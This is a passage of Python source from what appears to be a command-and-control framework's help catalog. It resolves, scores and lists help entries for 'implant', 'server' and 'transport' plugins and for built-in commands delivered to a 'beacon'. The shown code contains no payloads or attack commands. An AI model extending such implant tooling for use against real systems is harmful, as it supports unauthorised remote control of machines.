        "delivered_to_beacon": False,
    }


def get_plugin_help(kind: str, name: str, manifest: dict | None = None, plugin_path: Path | str | None = None) -> dict:
    if plugin_path is None:
        return _legacy_or_auto_help(kind, name, manifest)
    expected_path = str(sidecar_path(plugin_path))
    sidecar = load_help_file(plugin_path, manifest)
    if sidecar and sidecar.get("valid") and isinstance(sidecar.get("document"), dict):
        document = sidecar["document"]
        return {
            "summary": document.get("summary", ""),
            "usage": document.get("usage", ""),
            "args": list(document.get("args") or []),
            "examples": list(document.get("examples") or []),
            "notes": document.get("notes", ""),
            "quick": list(document.get("quick") or []),
            "source": "sidecar_help",
            "help_source": "sidecar_help",
            "help_path": sidecar.get("path") or expected_path,
            "help_valid": True,
            "delivered_to_beacon": False,
        }
    fallback = _legacy_or_auto_help(kind, name, manifest)
    fallback["quick"] = []
    fallback["help_source"] = fallback.get("source", "auto_fallback")
    fallback["help_path"] = expected_path
    fallback["help_valid"] = not bool(sidecar)
    if sidecar and not sidecar.get("valid"):
        fallback["help_error"] = sidecar.get("error", "invalid help file")
    return fallback


def command_aliases(meta: dict) -> list[str]:
    commands = [str(item) for item in (meta.get("commands") or []) if item]
    values = {str(meta.get("name") or "").lower(), str(meta.get("name") or "").split("/")[-1].lower()}
    for command in commands:
        lower = command.lower()
        values.add(lower)
        if meta.get("kind") == "implant" and len(lower) > 1 and lower[0] in {"l", "w"}:
            values.add(lower[1:])
    return sorted(item for item in values if item)


def brief_plugin_help(meta: dict) -> dict:
    help_data = meta.get("help") or get_plugin_help(
        str(meta.get("kind") or ""),
        str(meta.get("name") or ""),
        meta.get("manifest") or {},
    )
    commands = [str(item) for item in (meta.get("commands") or []) if item]
    return {
        "kind": meta.get("kind") or "implant",
        "name": meta.get("name") or "",
        "display_name": meta.get("display_name") or meta.get("name") or "",
        "commands": commands,
        "aliases": command_aliases(meta),
        "platform": meta.get("platform") or "all",
        "risk": meta.get("risk") or "R1",
        "summary": help_data.get("summary", ""),
        "usage": help_data.get("usage", ""),
        "args": list(help_data.get("args") or []),
        "examples": list(help_data.get("examples") or []),
        "notes": help_data.get("notes", ""),
        "source": help_data.get("source", "server_help_catalog"),
        "delivered_to_beacon": False,
    }


def builtin_help_item(name: str) -> dict:
    spec = BUILTIN_HELP.get(name) or {}
    return {
        "kind": "builtin",
        "name": name,
        "display_name": f"内置命令 {name}",
        "commands": [name],
        "aliases": [name],
        "platform": "all",
        "risk": "R0",
        "summary": spec.get("summary", ""),
        "usage": spec.get("usage", ""),
        "args": list(spec.get("args") or []),
        "examples": list(spec.get("examples") or []),
        "notes": spec.get("notes", ""),
        "source": "server_help_catalog",
        "delivered_to_beacon": False,
    }


def all_builtin_help() -> list[dict]:
    return [builtin_help_item(name) for name in BUILTIN_HELP]


def resolve_plugin_help(metas: list[dict], query: str = "", platform: str = "", kind: str | None = None) -> dict:
    platform = str(platform or "").strip().lower()
    query = str(query or "").strip()
    if query.lower().startswith("help "):
        query = query[5:].strip()
    query = query.lstrip("./").strip()

    candidates: list[dict] = []
    for meta in metas:
        if kind and str(meta.get("kind") or "") != kind:
            continue
        candidates.append(brief_plugin_help(meta))
    builtin_items = all_builtin_help()

    if not query or query.lower() in {"all", "*", "?"}:
        items = []
        for item in candidates:
            if platform and item.get("kind") == "implant":
                item_platform = str(item.get("platform") or "all").lower()
                if item_platform not in {platform, "all", ""}:
                    continue
            items.append(item)
        items.sort(key=lambda item: (
            {"implant": 0, "server": 1, "transport": 2}.get(item.get("kind"), 9),
            str(item.get("platform") or ""),
            (item.get("commands") or [item.get("name")])[0],
        ))
        return {
            "found": True,
            "list": True,
            "query": query,
            "platform": platform,
            "items": items,
            "builtins": builtin_items if not kind else [],
            "total": len(items),
        }

    q = query.lower()

    def score(item: dict) -> int:
        name = str(item.get("name") or "").lower()
        stem = name.split("/")[-1]
        display = str(item.get("display_name") or "").lower()
        summary = str(item.get("summary") or "").lower()
        commands = [str(value).lower() for value in (item.get("commands") or [])]
        aliases = [str(value).lower() for value in (item.get("aliases") or [])]
        value = 0
        if q == name or q == stem:
            value = max(value, 130)
        if q in commands:
            value = max(value, 120)
        if q in aliases:
            value = max(value, 100)
        if q == display:
            value = max(value, 95)
        if q and (q in display or q in summary):
            value = max(value, 60)
        if len(q) >= 2 and any(alias.startswith(q) for alias in aliases):
            value = max(value, 35)
        if value:
            item_platform = str(item.get("platform") or "all").lower()
            if platform:
                if item_platform in {platform, "all", ""}:
                    value += 15
                elif item.get("kind") == "implant":
                    value -= 70
        return value

    scored: list[tuple[int, dict]] = []
    for item in candidates + builtin_items:
        value = score(item)
        if value > 0:
            scored.append((value, item))
    scored.sort(key=lambda pair: (-pair[0], 0 if pair[1].get("kind") == "builtin" else 1))
    if not scored:
        return {"found": False, "query": query, "error": f"未找到插件或命令：{query}。可输入 help 查看当前平台插件列表。"}

    best_score, best_item = scored[0]
    tied = [item for value, item in scored if value == best_score]
    if len(tied) == 1 or best_score >= 120:
        matches = [item for _, item in scored[:8]]
        return {
            "found": True,
            "list": False,
            "query": query,
            "item": best_item,
            "matches": matches if len(matches) > 1 else [],
        }
    matches = [item for _, item in scored[:20]]
    return {
        "found": True,
        "list": False,
        "query": query,
        "item": None,
        "matches": matches,
    }
